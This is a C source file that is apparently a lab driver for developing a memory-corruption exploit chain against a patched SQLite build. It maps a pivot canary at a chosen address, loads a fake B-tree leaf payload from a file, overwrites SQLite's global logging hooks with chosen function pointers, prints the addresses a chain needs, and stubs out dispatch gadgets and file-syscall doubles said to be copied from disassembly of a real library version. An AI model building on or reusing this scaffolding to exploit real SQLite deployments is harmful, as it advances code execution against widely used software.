/*
 * sim_trig.c - trig2-lab driver (Linux x86_64, SQLite 3.54.0 base, XZone sim +
 * NB_DBG/NB_SETCOOKIE/NB_SQLEXEC instrumentation, -DSQLITE_ENABLE_SQLLOG).
 * Lab only.
 *
 * Modes (same as agents/kvs-reopen-lab/sim_kvs.c plus probe/canary):
 *   run    <db> <out>       sqlite3_open_v2(READONLY) + VACUUM main INTO out
 *   reopen <path> <sql>     sqlite3_open_v2(READWRITE) + sqlite3_exec(sql)
 *   each   <path> <sql>     READWRITE, split on ';', rc per statement
 *   ro     <path> <sql>     READONLY + sqlite3_exec(sql)
 *   schema <path>           dump sqlite_schema rows (writable_schema=ON)
 *   probe                   print lab addresses (xlog/plogarg/xsqllog/psqllogarg/leaf)
 *
 * Env:
 *   XZ_PIVOT_LOW=<hex>   canary page mapped at (heap high32 | low) (as sim_arb.c)
 *   TRIG_HOOKS=1         in reopen/each/ro: install lab hooks xLog=nb_xlog_target
 *                        (pLogArg=0x1122334455667788) and xSqllog=nb_sqllog_target
 *                        (pSqllogArg=0x8877665544332211) right after open.
 *                        Lab stand-in for the SetCookie writes to sqlite3Config.
 *   NB_SQLLOG_TRACE=1    vdbeInvokeSqllog trace (trig_patch.py)
 *   NB_SQLEXEC=1         OP_SqlExec trace
 *   NB_SETCOOKIE=1       OP_SetCookie trace
 *   NB_DBG=1             NBREADY/NBEXEC trace (dbg_patch.py)
 *   XZ_FAKE_FILE=<file>  bytes loaded into xz_fake_leaf (p4 of OP_SqlExec)
 */
#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
#include <string.h>
#include <stdint.h>
#include <sys/mman.h>
#include <signal.h>
#include <ucontext.h>
#include <execinfo.h>
#include <errno.h>
#include <fcntl.h>
#include <sys/stat.h>
#include "sqlite3.h"

unsigned char xz_fake_leaf[4096] __attribute__((used));
/* ro-trig2-lab: read-only SQL strings, lab stand-ins for libsqlite3 27.3
 * __TEXT.__cstring constants (agents/vdbe-rop/dsc_sql_strings.txt).  They are
 * NOT written by the payload: OP_SqlExec p4 and open()'s path both point here. */
static const char nb_ro_0[]  = "PRAGMA table_list";
static const char nb_ro_1[]  = "PRAGMA user_version";
static const char nb_ro_2[]  = "PRAGMA page_count";
static const char nb_ro_3[]  = "PRAGMA schema_version";
static const char nb_ro_4[]  = "SELECT 1 FROM sqlite_master LIMIT 1";
static const char nb_ro_5[]  = "PRAGMA database_list";
static const char nb_ro_6[]  = "PRAGMA main.cache_size";
static const char nb_ro_7[]  = "PRAGMA integrity_check";
static const char nb_ro_8[]  = "PRAGMA foreign_keys=OFF;";
static const char nb_ro_9[]  = "PRAGMA journal_mode=DELETE";
static const char nb_ro_10[] = "PRAGMA main.journal_mode";
static const char nb_ro_11[] = "PRAGMA main.cache_spill";
static const char *const nb_ro_all[] = { nb_ro_0, nb_ro_1, nb_ro_2, nb_ro_3, nb_ro_4, nb_ro_5,
                                         nb_ro_6, nb_ro_7, nb_ro_8, nb_ro_9, nb_ro_10, nb_ro_11 };
#define NB_RO_N 12
static volatile uint32_t *g_canary = 0;
static void nb_chain_summary(const char *when);
#define NB_CHAIN_A0_OFF 0x400
unsigned long nb_dispR_real(void *p, void *x1, const char *x2, int x3);
unsigned long nb_dispC(void *p, void *x1, const char *x2, int x3);
unsigned long nb_dispA(void *p, void *x1, const char *x2, int x3);
long nb_lab_open2(const char *path, unsigned long flags, unsigned long x2, unsigned long x3);
long nb_lab_fchmod(long fd, unsigned long mode, unsigned long x3, unsigned long x4);
long nb_lab_close(long fd, unsigned long a1, unsigned long a2, unsigned long a3);
long nb_lab_ftruncate(long fd, unsigned long len, unsigned long x3, unsigned long x4);
unsigned long nb_unixclose(unsigned long a0, unsigned long x1, unsigned long x2);
extern unsigned long nb_asys_munmap_slot;

int nb_sqllog_trace = 0;
extern void *nb_cfg_xlog(void);
extern void *nb_cfg_plogarg(void);
extern void *nb_cfg_xsqllog(void);
extern void *nb_cfg_psqllogarg(void);

/* -DSQLITE_ENABLE_SQLLOG expects the application to provide this init hook. */
void sqlite3_init_sqllog(void){}

static unsigned long g_sqllog_hits = 0;
void nb_sqllog_target(void *pArg, void *db, const char *zSql, int iStmt){
  g_sqllog_hits++;
  fprintf(stderr, "NBSQL_HOOK n=%lu pArg=%p db=%p iStmt=%d len=%zu sql=%.200s\n",
          g_sqllog_hits, pArg, db, iStmt, zSql ? strlen(zSql) : 0UL,
          zSql ? zSql : "(null)");
}
static unsigned long g_xlog_hits = 0;
void nb_xlog_target(void *pArg, int rc, const char *zMsg){
  g_xlog_hits++;
  fprintf(stderr, "NBXLOG_TARGET n=%lu pArg=%p rc=%d msg=%.200s\n",
          g_xlog_hits, pArg, rc, zMsg ? zMsg : "(null)");
}

static void nb_segv(int sig, siginfo_t *si, void *uc){
  void *bt[24];
  int n, i;
  fprintf(stderr, "NBSEGV sig=%d addr=%p rip=%p\n", sig, si ? si->si_addr : 0,
          (void *)((ucontext_t *)uc)->uc_mcontext.gregs[REG_RIP]);
  n = backtrace(bt, 24);
  for (i = 0; i < n; i++) fprintf(stderr, "  NBSEGV_BT[%d]=%p\n", i, bt[i]);
  if( g_canary ) fprintf(stderr, "XZ_PIVOT_AFTER_SEGV=%08x\n", *g_canary);
  nb_chain_summary("segv");
  _exit(139);
}
static void nb_install(void){
  struct sigaction sa; memset(&sa, 0, sizeof(sa));
  sa.sa_sigaction = nb_segv; sa.sa_flags = SA_SIGINFO;
  sigaction(SIGSEGV, &sa, 0); sigaction(SIGBUS, &sa, 0);
}

static void load_fake_leaf(void){
  const char *fakef = getenv("XZ_FAKE_FILE");
  if (fakef && fakef[0]) {
    FILE *fp = fopen(fakef, "rb");
    if (fp) {
      size_t n = fread(xz_fake_leaf, 1, sizeof(xz_fake_leaf), fp);
      fclose(fp);
      fprintf(stderr, "XZ_FAKE_LEAF_ADDR=%p bytes=%zu\n", (void *)xz_fake_leaf, n);
    }
  } else {
    fprintf(stderr, "XZ_FAKE_LEAF_ADDR=%p\n", (void *)xz_fake_leaf);
  }
}

static void setup_canary(void){
  const char *low = getenv("XZ_PIVOT_LOW");
  void *probe;
  uintptr_t base;
  void *m;
  if (!low || !low[0]) return;
  probe = mmap(NULL, 0x1000, PROT_READ | PROT_WRITE, MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
  if (probe == MAP_FAILED) { perror("probe mmap"); exit(1); }
  base = (((uintptr_t)probe & ~(uintptr_t)0xffffffffULL)
          | (uintptr_t)(strtoull(low, 0, 16) - 0x1000));
  munmap(probe, 0x1000);
  m = mmap((void *)base, 0x4000, PROT_READ | PROT_WRITE,
           MAP_PRIVATE | MAP_ANONYMOUS | MAP_FIXED, -1, 0);
  if (m == MAP_FAILED) { perror("canary mmap"); exit(1); }
  g_canary = (volatile uint32_t *)(base + 0x1000);
  *g_canary = 0x11111111u;
  fprintf(stderr, "XZ_PIVOT_CANARY=%p low=%08x\n", (void *)g_canary,
          (unsigned)(uintptr_t)g_canary);
}

static void install_hooks(void){
  if( getenv("TRIG_HOOKS") ){
    *(void **)nb_cfg_xlog() = (void *)nb_xlog_target;
    *(void **)nb_cfg_plogarg() = (void *)0x1122334455667788ULL;
    *(void **)nb_cfg_xsqllog() = (void *)nb_sqllog_target;
    *(void **)nb_cfg_psqllogarg() = (void *)0x8877665544332211ULL;
    fprintf(stderr, "TRIG_HOOKS_INSTALLED xlog=%p xsqllog=%p\n",
            (void *)nb_xlog_target, (void *)nb_sqllog_target);
  }
}

static int open_db(const char *path, int flags, sqlite3 **pdb) {
  int rc = sqlite3_open_v2(path, pdb, flags, 0);
  if (rc != SQLITE_OK) {
    fprintf(stderr, "open(%s) flags=%d rc=%d: %s\n", path, flags, rc,
            *pdb ? sqlite3_errmsg(*pdb) : "(no db)");
    return rc;
  }
  return SQLITE_OK;
}

static int mode_run(const char *dbpath, const char *out) {
  sqlite3 *db = 0;
  char sql[2048];
  char *err = 0;
  int rc = open_db(dbpath, SQLITE_OPEN_READONLY, &db);
  if (rc != SQLITE_OK) return 2;
  remove(out);
  snprintf(sql, sizeof(sql), "VACUUM main INTO '%s'", out);
  rc = sqlite3_exec(db, sql, 0, 0, &err);
  printf("VACUUM main INTO '%s': rc=%d extended=%d err=%s\n",
         out, rc, sqlite3_extended_errcode(db), err ? err : "(none)");
  sqlite3_free(err);
  sqlite3_close(db);
  if( g_canary ) fprintf(stderr, "XZ_PIVOT_VALUE=%08x qword=%08x%08x\n", *g_canary,
        ((volatile uint32_t *)g_canary)[1], ((volatile uint32_t *)g_canary)[0]);
  return rc == SQLITE_OK ? 0 : 3;
}

static int mode_exec(const char *path, const char *sql, int flags, const char *label) {
  sqlite3 *db = 0;
  char *err = 0;
  int rc = open_db(path, flags, &db);
  if (rc != SQLITE_OK) return 2;
  install_hooks();
  rc = sqlite3_exec(db, sql, 0, 0, &err);
  printf("%s: sqlite3_exec(%.200s) rc=%d extended=%d err=%s\n",
         label, sql, rc, sqlite3_extended_errcode(db), err ? err : "(none)");
  sqlite3_free(err);
  sqlite3_close(db);
  if( g_canary ) fprintf(stderr, "XZ_PIVOT_VALUE=%08x qword=%08x%08x\n", *g_canary,
        ((volatile uint32_t *)g_canary)[1], ((volatile uint32_t *)g_canary)[0]);
  return rc == SQLITE_OK ? 0 : 3;
}

static int mode_each(const char *path, const char *sql) {
  sqlite3 *db = 0;
  char buf[2048];
  char *p, *semi;
  int rc, n = 0;
  rc = open_db(path, SQLITE_OPEN_READWRITE, &db);
  if (rc != SQLITE_OK) return 2;
  install_hooks();
  snprintf(buf, sizeof(buf), "%s", sql);
  p = buf;
  while (*p) {
    while (*p == ' ' || *p == '\t' || *p == '\n') p++;
    if (!*p) break;
    semi = strchr(p, ';');
    if (semi) *semi = 0;
    n++;
    rc = sqlite3_exec(db, p, 0, 0, 0);
    printf("EACH[%d] stmt=\"%s\" rc=%d extended=%d err=%s\n",
           n, p, rc, sqlite3_extended_errcode(db), sqlite3_errmsg(db));
    fflush(stdout);
    if (!semi) break;
    p = semi + 1;
  }
  printf("EACH_DONE n=%d\n", n);
  sqlite3_close(db);
  return 0;
}

static int mode_schema(const char *path) {
  sqlite3 *db = 0;
  sqlite3_stmt *st = 0;
  int rc = open_db(path, SQLITE_OPEN_READONLY, &db);
  if (rc != SQLITE_OK) return 2;
  sqlite3_exec(db, "PRAGMA writable_schema=ON", 0, 0, 0);
  rc = sqlite3_prepare_v2(db, "SELECT type,name,tbl_name,rootpage,length(sql),sql FROM sqlite_schema ORDER BY rowid", -1, &st, 0);
  if (rc != SQLITE_OK) {
    printf("SCHEMA prepare rc=%d: %s\n", rc, sqlite3_errmsg(db));
    sqlite3_close(db);
    return 3;
  }
  while (sqlite3_step(st) == SQLITE_ROW) {
    const char *sql = (const char *)sqlite3_column_text(st, 5);
    printf("SCHEMA rowid_row type=%s name=%s tbl=%s root=%d sqllen=%d sql=%.400s\n",
           sqlite3_column_text(st, 0), sqlite3_column_text(st, 1),
           sqlite3_column_text(st, 2), sqlite3_column_int(st, 3),
           sqlite3_column_int(st, 4), sql ? sql : "(null)");
  }
  sqlite3_finalize(st);
  sqlite3_close(db);
  return 0;
}

static int mode_probe(void) {
  printf("XLOG=%p PLOGARG=%p XSQLLOG=%p PSQLLOGARG=%p LEAF=%p SQLLOG_HOOK=%p XLOG_HOOK=%p\n",
         nb_cfg_xlog(), nb_cfg_plogarg(), nb_cfg_xsqllog(), nb_cfg_psqllogarg(),
         (void *)xz_fake_leaf, (void *)nb_sqllog_target, (void *)nb_xlog_target);
  printf("DISPRREAL=%p DISPC=%p DISPA=%p OPEN2=%p CLOSE=%p FCHMOD=%p FTRUNC=%p"
         " UNIXCLOSE=%p MUNMAPSLOT=%p A0=%p\n",
         (void *)nb_dispR_real, (void *)nb_dispC, (void *)nb_dispA,
         (void *)nb_lab_open2, (void *)nb_lab_close, (void *)nb_lab_fchmod,
         (void *)nb_lab_ftruncate, (void *)nb_unixclose,
         (void *)&nb_asys_munmap_slot, (void *)(xz_fake_leaf + NB_CHAIN_A0_OFF));
  {
    int i;
    printf("RO_N=%d", NB_RO_N);
    for (i = 0; i < NB_RO_N; i++) printf(" RO%d=%p", i, (const void *)nb_ro_all[i]);
    printf("\n");
  }
  return 0;
}

/* ---------------- trig2-lab chain additions ---------------- */
/* Doublures copied from agents/realr-chain-lab/sim_realr.c (fideles aux
 * desassemblages 27.3) : R_real (vrai R), C (IOKit), A (_Launch), T (unixClose),
 * open2, fchmod, close, ftruncate.  Sert au test de la chaine fd dans le 2e
 * temps (connexion RW, trigger). */
volatile int nb_munmap_orig_hits = 0;
static unsigned long nb_lab_fake_munmap(unsigned long a, unsigned long b){
  nb_munmap_orig_hits++;
  fprintf(stderr, "NBXSC_MUNMAP_ORIG called a=0x%016lx b=0x%016lx (slot NOT swapped)\n", a, b);
  return 0;
}
unsigned long nb_asys_munmap_slot = 0;
volatile int nb_dispRreal_hits = 0, nb_dispC_hits = 0, nb_dispA_hits = 0, nb_dispA_ok = 0;
volatile int nb_unixclose_hits = 0;
volatile int nb_open2_hits = 0, nb_close_hits = 0, nb_chmod_hits = 0, nb_trunc_hits = 0;
volatile long nb_last_fd = -1, nb_cl_rc = -777, nb_c_rc = -777, nb_t_rc = -777;
static char nb_open_path[160];
static unsigned long nb_open_flags = 0;

unsigned long nb_dispR_real(void *p, void *x1, const char *x2, int x3){
  unsigned long *q = (unsigned long *)p;
  unsigned long fn = q[2], r;
  nb_dispRreal_hits++;
  fprintf(stderr, "NBRR_R n=%d p=%p fn=0x%016lx x1=%p x2=%p x3=%d\n",
          nb_dispRreal_hits, p, fn, x1, (void *)x2, x3);
  r = ((unsigned long (*)(void *, void *, const char *, int))fn)(p, x1, x2, x3);
  q[4] = r;
  fprintf(stderr, "NBRR_R_RET stored [p+0x20]=0x%016lx\n", r);
  return r;
}

unsigned long nb_dispC(void *p, void *x1, const char *x2, int x3){
  unsigned long *q = (unsigned long *)p;
  unsigned long fn = q[5], a0 = q[4], a1 = q[6], r;
  (void)x1; (void)x2;
  nb_dispC_hits++;
  fprintf(stderr, "NBRR_C n=%d p=%p fn=0x%016lx a0=0x%016lx a1=0x%016lx x3=%d\n",
          nb_dispC_hits, p, fn, a0, a1, x3);
  if( fn == 0 ){ fprintf(stderr, "NBRR_C fn==0 -> return 0\n"); return 0; }
  r = ((unsigned long (*)(unsigned long, unsigned long, unsigned long, int))fn)(a0, a1, fn, x3);
  fprintf(stderr, "NBRR_C_RET r=0x%016lx\n", r);
  return r;
}

unsigned long nb_dispA(void *p, void *x1, const char *x2, int x3){
  unsigned long *q = (unsigned long *)p;
  unsigned long fn = q[2], a0 = q[3], a1 = q[4], r;
  unsigned old_lo, old_hi, new_lo;
  (void)x1;
  if( fn == 0 ) return 0;
  nb_dispA_hits++;
  fprintf(stderr, "NBXSC_DISPA p=%p fn=0x%016lx a0=0x%016lx a1=0x%016lx\n", p, fn, a0, a1);
  r = ((unsigned long (*)(unsigned long, unsigned long, const char *, int))fn)(a0, a1, x2, x3);
  old_lo = ((unsigned int *)&q[5])[0]; old_hi = ((unsigned int *)&q[5])[1];
  new_lo = old_lo | ((r & 0xffffffffUL) == 0 ? 1u : 0u);
  ((unsigned int *)&q[5])[0] = new_lo; ((unsigned int *)&q[5])[1] = 0;
  nb_dispA_ok = (int)(new_lo & 1u);
  fprintf(stderr, "NBXSC_DISPA_RET r=0x%016lx [p+0x28] 32-bit store old=%08x|%08x -> %08x|00000000\n",
          r, old_hi, old_lo, new_lo);
  return r;
}

long nb_lab_open2(const char *path, unsigned long flags, unsigned long x2, unsigned long x3){
  int fd;
  (void)x3;
  nb_open2_hits++;
  if( path && (unsigned long)path < 0x1000UL ){
    nb_last_fd = -1; nb_open_path[0] = 0;
    fprintf(stderr, "NBFC_OPEN2 n=%d path=(bad ptr 0x%lx) -> fd=-1 errno=EFAULT\n",
            nb_open2_hits, (unsigned long)path);
    return -1;
  }
  if( path ) snprintf(nb_open_path, sizeof(nb_open_path), "%.150s", path); else nb_open_path[0]=0;
  nb_open_flags = flags;
  fd = open(path, (int)(flags & 0xffffffffUL), (mode_t)(x2 & 0777UL));
  nb_last_fd = fd;
  fprintf(stderr, "NBFC_OPEN2 n=%d path=\"%s\" flags=0x%lx mode=0%o (x2=0x%lx) -> fd=%d errno=%d\n",
          nb_open2_hits, path ? path : "(null)", flags, (unsigned)(x2 & 0777UL), x2, fd, fd < 0 ? errno : 0);
  return fd;
}

long nb_lab_fchmod(long fd, unsigned long mode, unsigned long x3, unsigned long x4){
  int r;
  (void)x3; (void)x4;
  nb_chmod_hits++;
  r = fchmod((int)fd, (mode_t)(mode & 07777UL));
  nb_c_rc = r;
  fprintf(stderr, "NBFC_FCHMOD n=%d fd=%ld mode=0%o -> r=%d errno=%d\n",
          nb_chmod_hits, fd, (unsigned)(mode & 07777UL), r, r < 0 ? errno : 0);
  return r;
}

long nb_lab_close(long fd, unsigned long a1, unsigned long a2, unsigned long a3){
  int r;
  (void)a1; (void)a2; (void)a3;
  nb_close_hits++;
  r = close((int)fd);
  nb_cl_rc = r;
  fprintf(stderr, "NBFC_CLOSE n=%d fd=%ld -> r=%d errno=%d\n", nb_close_hits, fd, r, r < 0 ? errno : 0);
  return r;
}

long nb_lab_ftruncate(long fd, unsigned long len, unsigned long x3, unsigned long x4){
  int r;
  (void)x3; (void)x4;
  nb_trunc_hits++;
  r = ftruncate((int)fd, (off_t)len);
  nb_t_rc = r;
  fprintf(stderr, "NBFC_FTRUNC n=%d fd=%ld len=%lu -> r=%d errno=%d\n",
          nb_trunc_hits, fd, len, r, r < 0 ? errno : 0);
  return r;
}

unsigned long nb_unixclose(unsigned long a0, unsigned long x1, unsigned long x2){
  unsigned char *A = (unsigned char *)a0;
  unsigned long v;
  nb_unixclose_hits++;
  fprintf(stderr, "NBXSC_UNIXCLOSE T pFile=0x%016lx x1=0x%lx\n", a0, x1);
  if( a0 == 0 ){ fprintf(stderr, "NBXSC_UNIXCLOSE pFile NULL -> return\n"); return 0; }
  if( *(unsigned long *)(A + 0xa0) )
    fprintf(stderr, "NBXSC_UNIXCLOSE branch(a): [pFile+0xa0]=0x%016lx != 0 (lab: ignored)\n",
            *(unsigned long *)(A + 0xa0));
  if( *(unsigned long *)(A + 0x10) )
    fprintf(stderr, "NBXSC_UNIXCLOSE branch(b): [pFile+0x10]=0x%016lx != 0 (lab: ignored)\n",
            *(unsigned long *)(A + 0x10));
  v = *(unsigned long *)(A + 0x68);
  if( v ){
    unsigned long fn = *(volatile unsigned long *)&nb_asys_munmap_slot;
    unsigned long a1 = *(unsigned long *)(A + 0x58);
    fprintf(stderr, "NBXSC_CALL slot(munmap)@%p=0x%016lx arg0=0x%016lx arg1=0x%016lx\n",
            (void *)&nb_asys_munmap_slot, fn, v, a1);
    ((unsigned long (*)(unsigned long, unsigned long, unsigned long))fn)(v, a1, x2);
  }else{
    fprintf(stderr, "NBXSC_UNIXCLOSE [pFile+0x68]==0 -> call skipped\n");
  }
  *(unsigned long *)(A + 0x68) = 0;
  *(unsigned long *)(A + 0x50) = 0; *(unsigned long *)(A + 0x58) = 0; *(unsigned long *)(A + 0x60) = 0;
  {
    unsigned int fd = *(unsigned int *)(A + 0x18);
    if( fd & 0x80000000u )
      fprintf(stderr, "NBXSC_UNIXCLOSE close skipped ([pFile+0x18]=0x%08x)\n", fd);
    else
      fprintf(stderr, "NBXSC_UNIXCLOSE close path fd=%u (lab: aSyscall.close not simulated)\n", fd);
  }
  if( *(unsigned long *)(A + 0x30) )
    fprintf(stderr, "NBXSC_UNIXCLOSE branch(f): [pFile+0x30]=0x%016lx != 0 (lab: ignored)\n",
            *(unsigned long *)(A + 0x30));
  memset(A, 0, 0xc0);
  fprintf(stderr, "NBXSC_UNIXCLOSE zeroised pFile..pFile+0xbf\n");
  (void)x2;
  return 0;
}

static void nb_chain_summary(const char *when){
  fprintf(stderr, "NBTR_SUMMARY(%s) dispRreal=%d dispC=%d dispa=%d open2=%d close=%d fchmod=%d ftrunc=%d"
          " last_fd=%ld path=\"%s\" cl_rc=%ld c_rc=%ld t_rc=%ld\n",
          when, nb_dispRreal_hits, nb_dispC_hits, nb_dispA_hits, nb_open2_hits, nb_close_hits,
          nb_chmod_hits, nb_trunc_hits, nb_last_fd, nb_open_path, nb_cl_rc, nb_c_rc, nb_t_rc);
}

int main(int argc, char **argv) {
  nb_install();
  if (getenv("NB_SQLLOG_TRACE")) nb_sqllog_trace = 1;
  if (argc < 2) {
    fprintf(stderr, "usage: %s probe | run <db> <out> | reopen <path> <sql> | each <path> <sql> | ro <path> <sql> | schema <path>\n", argv[0]);
    return 1;
  }
  load_fake_leaf();
  setup_canary();
  nb_asys_munmap_slot = (unsigned long)&nb_lab_fake_munmap;
  if (strcmp(argv[1], "probe") == 0) return mode_probe();
  if (argc < 3) { fprintf(stderr, "bad args\n"); return 1; }
  if (strcmp(argv[1], "run") == 0 && argc >= 4) return mode_run(argv[2], argv[3]);
  if (strcmp(argv[1], "reopen") == 0 && argc >= 4) {
    printf("PLUGIN_SQL=%s\n", argv[3]);
    return mode_exec(argv[2], argv[3], SQLITE_OPEN_READWRITE, "reopen_rw");
  }
  if (strcmp(argv[1], "each") == 0 && argc >= 4) return mode_each(argv[2], argv[3]);
  if (strcmp(argv[1], "ro") == 0 && argc >= 4) return mode_exec(argv[2], argv[3], SQLITE_OPEN_READONLY, "ro");
  if (strcmp(argv[1], "schema") == 0) return mode_schema(argv[2]);
  fprintf(stderr, "bad args\n");
  return 1;
}
